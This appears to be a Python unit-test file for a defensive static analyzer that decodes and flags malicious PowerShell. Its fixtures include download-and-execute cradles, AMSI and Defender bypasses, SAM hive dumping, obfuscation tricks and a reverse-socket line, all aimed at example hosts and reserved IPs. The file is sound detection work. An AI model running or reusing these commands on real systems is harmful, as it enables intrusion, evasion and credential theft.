"""Behavioral tests for static PowerShell payload analysis; invented fixtures only."""
import base64
import gzip
import hashlib
import time
import unittest
import zlib

from voyager.analyzers.anomalies import powershell as ps


def encoded(text):
    return base64.b64encode(text.encode("utf-16le")).decode("ascii")


class PowerShellTests(unittest.TestCase):
    def test_encoded_switch_variants_and_padding(self):
        blob = encoded("Get-ADUser -Filter *")
        for switch in ("-e", "-ec", "-en", "-enc", "-EncodedCommand", "-EncodedArguments", "/e", "/enc"):
            with self.subTest(switch=switch):
                decoded = ps.decode_payloads(f'powershell.exe {switch} "{blob.rstrip("=")}"')
                self.assertIn("Get-ADUser -Filter *", [d["decoded"] for d in decoded])
                self.assertEqual("utf16le_b64", decoded[0]["encoding"])

    def test_convert_base64_and_nested_compressed_cradles(self):
        text = "IEX (iwr https://example.com/a.ps1)"
        plain = base64.b64encode(text.encode()).decode()
        self.assertIn(text, [d["decoded"] for d in ps.decode_payloads(f"[System.Convert]::FromBase64String('{plain}')")])
        for stream, packed, kind in (("GzipStream", gzip.compress(text.encode()), "gzip_b64"),
                                     ("DeflateStream", zlib.compress(text.encode()), "deflate_b64"),
                                     ("DeflateStream", zlib.compress(text.encode())[2:-4], "deflate_b64")):
            with self.subTest(stream=stream):
                blob = base64.b64encode(packed).decode()
                cradle = f"[Convert]::FromBase64String('{blob}'); New-Object IO.Compression.{stream}"
                decoded = ps.decode_payloads("powershell.exe -enc " + encoded(cradle))
                self.assertTrue(any(d["encoding"] == kind and d["decoded"] == text for d in decoded))

    def test_bounded_decompression_and_binary_garbage(self):
        blob = base64.b64encode(gzip.compress(b"A" * 70000)).decode()
        self.assertFalse(any(d["encoding"] == "gzip_b64" for d in ps.decode_payloads(
            f"[Convert]::FromBase64String('{blob}'); GzipStream")))
        garbage = base64.b64encode(bytes(range(256))).decode()
        self.assertEqual([], ps.decode_payloads("powershell.exe -enc " + garbage))

    def test_static_deobfuscation(self):
        cases = (("I`n`v`o`k`e-E`x`p`r`e`s`s`i`o`n", "Invoke-Expression"),
                 ("'I'+'E'+'X'", "IEX"),
                 ("[char[]](73,69,88)", "IEX"),
                 ("[char]73+[char]69+[char]88", "IEX"),
                 ("'{1}{0}{2}' -f 'E','I','X'", "IEX"))
        for sample, want in cases:
            with self.subTest(sample=sample):
                self.assertIn(want, [d["decoded"] for d in ps.decode_payloads(sample)])

    def test_download_cradle_and_encoded_severity(self):
        payload = "IEX (New-Object Net.WebClient).DownloadString('https://example.com/a.ps1')"
        result = ps.analyze("powershell.exe -enc " + encoded(payload))
        self.assertEqual(["ps.encoded", "ps.cradle"], ps.detect_rules(result))
        self.assertEqual("high", result["severity"])
        self.assertIn("download_cradle", result["categories"])
        self.assertIn("https://example.com/a.ps1", result["iocs"]["urls"])
        self.assertIn("example.com", result["iocs"]["hosts"])
        self.assertIn("Download", result["summary"])

    def test_download_variants_require_a_cradle(self):
        for command in ("iwr https://example.com/a.ps1", "irm https://example.org/a.ps1",
                        "Invoke-WebRequest https://example.com/a.ps1", "Start-BitsTransfer https://example.com/a.ps1",
                        "(New-Object Net.WebClient).DownloadData('https://example.com/a')"):
            with self.subTest(command=command):
                self.assertIn("ps.cradle", ps.detect_rules(ps.analyze(command, process="pwsh.exe")))
        self.assertNotIn("ps.cradle", ps.detect_rules(ps.analyze("Write-Output 'iwr works'", process="pwsh.exe")))

    def test_evasion_and_flags(self):
        for cmd in ("[Ref].Assembly.GetType('AmsiUtils')", "Set-MpPreference -DisableRealtimeMonitoring $true",
                    "[Diagnostics.Eventing.EventProvider]::WriteEvent"):
            with self.subTest(cmd=cmd):
                result = ps.analyze(cmd, process="powershell_ise.exe")
                self.assertIn("ps.evasion", ps.detect_rules(result))
                self.assertEqual("high", result["severity"])
        result = ps.analyze("powershell.exe -ep bypass -w hidden -nop -NonInteractive -STA -Command Get-Date")
        self.assertIn("ps.evasion", ps.detect_rules(result))
        self.assertEqual("medium", result["severity"])
        self.assertTrue({"bypass", "hidden", "nop", "noninteractive", "sta", "command"} <= set(result["flags"]))

    def test_credentials_lateral_persistence_discovery(self):
        samples = (("Get-Credential", "ps.creds", "credential_access"),
                   ("[pscredential]::new('demo', $secret)", "ps.creds", "credential_access"),
                   ("Invoke-Command -ComputerName node.example.test -ScriptBlock {whoami}", "ps.lateral", "lateral_movement"),
                   ("Enter-PSSession -ComputerName node.example.test", "ps.lateral", "lateral_movement"),
                   ("Invoke-WmiMethod -Class Win32_Process -Name Create", "ps.lateral", "lateral_movement"),
                   ("Register-ScheduledTask -TaskName Maintenance", "ps.persistence", "persistence"),
                   ("Set-ItemProperty HKCU:\\Software\\Policies\\Run -Name Update", "ps.persistence", "persistence"),
                   ("Get-ADComputer -Filter *", "ps.discovery", "discovery"),
                   ("whoami /priv", "ps.discovery", "discovery"))
        for text, rule, category in samples:
            with self.subTest(text=text):
                result = ps.analyze(text, process="pwsh.exe")
                self.assertIn(rule, ps.detect_rules(result))
                self.assertIn(category, result["categories"])

    def test_remote_parent_and_script_block_without_binary(self):
        result = ps.analyze("Get-Date", parent_process=r"C:\Windows\System32\wsmprovhost.exe", process="pwsh.exe")
        self.assertIn("ps.lateral", ps.detect_rules(result))
        rules, result = ps.scan("EventCode=4104 ScriptBlockText=Get-ADUser -Filter *")
        self.assertTrue(result["is_powershell"])
        self.assertIn("ps.discovery", rules)
        rules, result = ps.scan("EventCode=4103 Payload=Get-Credential")
        self.assertIn("ps.creds", rules)

    def test_benign_admin_and_fast_rejection(self):
        cmd = r"powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Scripts\check.ps1"
        rules, result = ps.scan(cmd)
        self.assertEqual([], rules)
        self.assertEqual("info", result["severity"])
        self.assertEqual(r"C:\Scripts\check.ps1", result["script_path"])
        self.assertEqual([], ps.detect_rules(result))
        self.assertEqual(([], None), ps.scan("ordinary event with no script context"))
        self.assertFalse(ps.is_powershell("ordinary event with no script context"))

    def test_template_stability_and_hash(self):
        a = r"powershell.exe -File C:\Users\sample\AppData\Local\Temp\job-12345\check.ps1 -Id 123456 -Guid 123e4567-e89b-12d3-a456-426614174000"
        b = r"powershell.exe -File C:\Users\other\AppData\Local\Temp\job-98765\check.ps1 -Id 987654 -Guid 123e4567-e89b-12d3-a456-426614174999"
        first, second = ps.analyze(a), ps.analyze(b)
        self.assertEqual(first["template"], second["template"])
        self.assertEqual(first["template_hash"], second["template_hash"])
        self.assertEqual(hashlib.sha1(first["template"].encode()).hexdigest()[:12], first["template_hash"])
        self.assertIn("check.ps1", first["template"])
        self.assertIn("-file", first["template"].lower())
        self.assertIn("<guid>", first["template"])
        self.assertIn("<temp>", first["template"])

    def test_iocs_from_decoded_and_unbounded_output(self):
        urls = [f"https://site{i}.example.test/a.ps1" for i in range(13)]
        text = " ; ".join(urls) + " ; 192.0.2.4 ; 198.51.100.8 ; " + r"C:\Scripts\demo.ps1 ; CORP\sample"
        result = ps.analyze("powershell.exe -enc " + encoded(text))
        self.assertEqual(13, len(result["iocs"]["urls"]))
        self.assertIn("192.0.2.4", result["iocs"]["ips"])
        self.assertIn("198.51.100.8", result["iocs"]["ips"])
        self.assertIn(r"C:\Scripts\demo.ps1", result["iocs"]["paths"])
        self.assertIn(r"CORP\sample", result["iocs"]["accounts"])

    def test_rule_metadata_and_result_shape(self):
        self.assertEqual([r.id for r in ps.RULES], list(ps.BY_ID))
        self.assertEqual("exec", ps.BY_ID["ps.cradle"].cat)
        result = ps.analyze("pwsh.exe -NoProfile")
        self.assertEqual({"is_powershell", "flags", "script_path", "decoded", "effective_text", "categories",
                          "indicators", "severity", "summary", "iocs", "template", "template_hash"}, set(result))
        for finding in ps.analyze("pwsh.exe -Command Get-Credential")["indicators"]:
            self.assertEqual({"category", "id", "sev", "title", "evidence"}, set(finding))
    def test_format_reconstruction_is_bounded_and_unclosed_input_is_fast(self):
        start = time.perf_counter()
        malformed = "'" + "{0}" * 12 + "' -f " + "x" * 12000
        self.assertEqual([], ps.decode_payloads(malformed))
        self.assertLess(time.perf_counter() - start, 1.5)
        oversized = "'" + "{0}" + "a" * 501 + "' -f 'X'"
        self.assertEqual([], ps.decode_payloads(oversized))

    def test_unix_variables_do_not_identify_powershell(self):
        for raw in ("bash -c echo $HOME", 'event={"path":"$PATH","id":"$id"}'):
            with self.subTest(raw=raw):
                self.assertFalse(ps.is_powershell(raw))
                self.assertEqual(([], None), ps.scan(raw))
        self.assertTrue(ps.is_powershell("$env:TEMP; Get-Date"))

    def test_paths_and_registry_hives_are_not_accounts(self):
        command = (r"powershell.exe -File C:\Windows\System32\helper.ps1 "
                   r"C:\Scripts\demo.ps1 HKCU\Software\Settings CORP\sample")
        self.assertEqual([r"CORP\sample"], ps.analyze(command)["iocs"]["accounts"])

    def test_credential_and_evasion_terms_need_action_context(self):
        for text in ("Get-ADUser sam", "Get-ChildItem C:\\vault\\logs", "Get-Service defender"):
            with self.subTest(text=text):
                result = ps.analyze(text, process="pwsh.exe")
                self.assertNotIn("ps.creds", ps.detect_rules(result))
                self.assertNotIn("ps.evasion", ps.detect_rules(result))
        for text in (r"reg save HKLM\SAM C:\Scripts\sam.hiv", "vaultcmd /list"):
            with self.subTest(text=text):
                self.assertIn("ps.creds", ps.detect_rules(ps.analyze(text, process="pwsh.exe")))

    def test_frombase64_marks_encoded_and_describes_url(self):
        body = "iwr https://example.com/a.ps1"
        blob = base64.b64encode(body.encode()).decode()
        result = ps.analyze(f"powershell.exe -Command [Convert]::FromBase64String('{blob}')")
        self.assertEqual(["ps.encoded", "ps.cradle"], ps.detect_rules(result))
        self.assertEqual("high", result["severity"])
        self.assertIn("https://example.com/a.ps1", result["summary"])

    def test_unambiguous_encoded_switch_prefixes(self):
        blob = encoded("Get-ADUser -Filter *")
        for switch in ("-enco", "-encodedcomm", "-encodedarg", "/encodedcomm"):
            with self.subTest(switch=switch):
                result = ps.analyze(f"powershell.exe {switch} '{blob}'")
                self.assertIn("encoded", result["flags"])
                self.assertEqual("Get-ADUser -Filter *", result["decoded"][0]["decoded"])
        self.assertEqual([], ps.decode_payloads("powershell.exe -ex " + blob))

    def test_split_literal_cradle_and_remote_host_ioc(self):
        result = ps.analyze("powershell.exe -Command ('Net.'+'WebClient').DownloadString('https://'+'example.com'+'/a.ps1')")
        self.assertIn("Net.WebClient", result["effective_text"])
        self.assertIn("https://example.com/a.ps1", result["iocs"]["urls"])
        self.assertIn("ps.cradle", ps.detect_rules(result))
        remote = ps.analyze("Invoke-Command -ComputerName node.example.test -ScriptBlock {Get-Date}", process="pwsh.exe")
        self.assertIn("node.example.test", remote["iocs"]["hosts"])
        self.assertIn("node.example.test", remote["summary"])
    def test_literal_join_and_char_arrays_in_hex_and_loops(self):
        samples = ("('I','E','X') -join ''", "-join ('I','E','X')", "[char[]](73,69,88) -join ''",
                   "[char]0x49+[char]0x45+[char]0x58", "[char[]](0x49,0x45,0x58)",
                   "(73,69,88 | % {[char]$_}) -join ''",
                   "(73,69,88 | ForEach-Object {[char]$_}) -join ''")
        for sample in samples:
            with self.subTest(sample=sample):
                decoded = ps.decode_payloads(sample)
                self.assertTrue(any("IEX" in item["decoded"] for item in decoded))

    def test_literal_replacements_and_reverse_slice(self):
        samples = (("'hXXps://example.com/a.ps1' -replace 'XX','tt'", "https://example.com/a.ps1"),
                   ("'I#E#X'.Replace('#','')", "IEX"),
                   ("'1sp.a/moc.elpmaxe//:sptth'[-1..-25] -join ''", "https://example.com/a.ps1"))
        for sample, want in samples:
            with self.subTest(sample=sample):
                self.assertTrue(any(want in item["decoded"] for item in ps.decode_payloads(sample)))

    def test_known_environment_character_slicing(self):
        samples = ("$env:ComSpec[4,15,25]-join''", "$PSHome[4]+$PSHome[30]+'x'",
                   "$ShellId[1]+$ShellId[13]+'x'", "$VerbosePreference.ToString()[1,3]+'x'-join''")
        for sample in samples:
            with self.subTest(sample=sample):
                result = ps.analyze(sample, process="pwsh.exe")
                self.assertIn("iex", result["effective_text"].lower())
                self.assertIn("obfuscation", result["categories"])
                self.assertIn("ps.evasion", ps.detect_rules(result))
                self.assertEqual("high", result["severity"])

    def test_backticked_convert_peels_into_base64_detection(self):
        blob = base64.b64encode(b"IEX (iwr https://example.com/a.ps1)").decode()
        sample = f"[Con`vert]::From`Base64`String('{blob}')"
        result = ps.analyze(sample, process="pwsh.exe")
        self.assertIn("https://example.com/a.ps1", result["effective_text"])
        self.assertIn("ps.encoded", ps.detect_rules(result))
        self.assertIn("ps.cradle", ps.detect_rules(result))

    def test_unresolved_runtime_obfuscation_still_flags_evasion(self):
        samples = ("$data -bxor $key", "$env:ComSpec[$idx] -join ''", "$PSHome[$idx]",
                   "$ShellId[$idx]", "'I' -join $unknown")
        for sample in samples:
            with self.subTest(sample=sample):
                result = ps.analyze(sample, process="pwsh.exe")
                self.assertIn("obfuscation", result["categories"])
                self.assertIn("ps.evasion", ps.detect_rules(result))
                self.assertEqual("high", result["severity"])
    def test_literal_assignment_and_urlsafe_base64(self):
        payload = "IEX ~~~"
        blob = base64.urlsafe_b64encode(payload.encode()).decode().rstrip("=")
        self.assertIn("-", blob)
        command = f"$b = '{blob}'; [Convert]::FromBase64String($b)"
        result = ps.analyze(command, process="pwsh.exe")
        self.assertIn(payload, result["effective_text"])
        self.assertIn("ps.encoded", ps.detect_rules(result))
        self.assertEqual("frombase64", result["decoded"][0]["encoding"])
        switch_blob = base64.urlsafe_b64encode(payload.encode("utf-16le")).decode().rstrip("=")
        self.assertIn(payload, [item["decoded"] for item in ps.decode_payloads("powershell.exe -enc " + switch_blob)])

    def test_hex_byte_array_is_decoded_without_execution(self):
        self.assertIn("IEX", [item["decoded"] for item in ps.decode_payloads("[byte[]](0x49,0x45,0x58)")])
    def test_delimiter_split_ascii_and_static_xor(self):
        samples = ("'73!69!88' -split '!' | %{[char][int]$_}", "('73,69,88'.Split(','))",
                   "[byte[]](0x63,0x6f,0x72) -bxor 0x2A")
        for sample in samples:
            with self.subTest(sample=sample):
                self.assertTrue(any("IEX" in item["decoded"] for item in ps.decode_payloads(sample)))
        data = bytes(value ^ 42 for value in b"IEX")
        blob = base64.b64encode(data).decode()
        sample = f"[Convert]::FromBase64String('{blob}') -bxor 42"
        self.assertIn("IEX", [item["decoded"] for item in ps.decode_payloads(sample)])

    def test_embedded_pe_and_shellcode_binary_metadata_and_iocs(self):
        pe = b"MZ\x00\x01\xff\xfe" + b"https://example.com/a.ps1\x00" + b"\x00\xff"
        sample = "[Convert]::FromBase64String('" + base64.b64encode(pe).decode() + "')"
        result = ps.analyze(sample, process="pwsh.exe")
        self.assertIn("pe_b64", [item["encoding"] for item in result["decoded"]])
        self.assertIn("sha256=" + hashlib.sha256(pe).hexdigest(), result["effective_text"])
        self.assertIn("https://example.com/a.ps1", result["iocs"]["urls"])
        self.assertIn("ps.cradle", ps.detect_rules(result))
        shell = b"\x90\x90\xcc\x00https://example.org/c\x00"
        text = "VirtualAlloc; [Convert]::FromBase64String('" + base64.b64encode(shell).decode() + "')"
        other = ps.analyze(text, process="pwsh.exe")
        self.assertIn("shellcode_b64", [item["encoding"] for item in other["decoded"]])
        self.assertIn("example.org", other["iocs"]["hosts"])
        self.assertIn("ps.cradle", ps.detect_rules(other))
        byte_array = ps.analyze("VirtualAlloc; [byte[]](0x90,0xcc,0x00,0x41)", process="pwsh.exe")
        self.assertIn("shellcode_bytes", [item["encoding"] for item in byte_array["decoded"]])

    def test_reverse_socket_target_is_high_severity(self):
        result = ps.analyze("New-Object System.Net.Sockets.TCPClient('198.51.100.5', 4444)", process="pwsh.exe")
        self.assertIn("ps.cradle", ps.detect_rules(result))
        self.assertEqual("high", result["severity"])
        self.assertIn("198.51.100.5", result["iocs"]["ips"])
        self.assertIn("198.51.100.5", result["summary"])


if __name__ == "__main__":
    unittest.main()
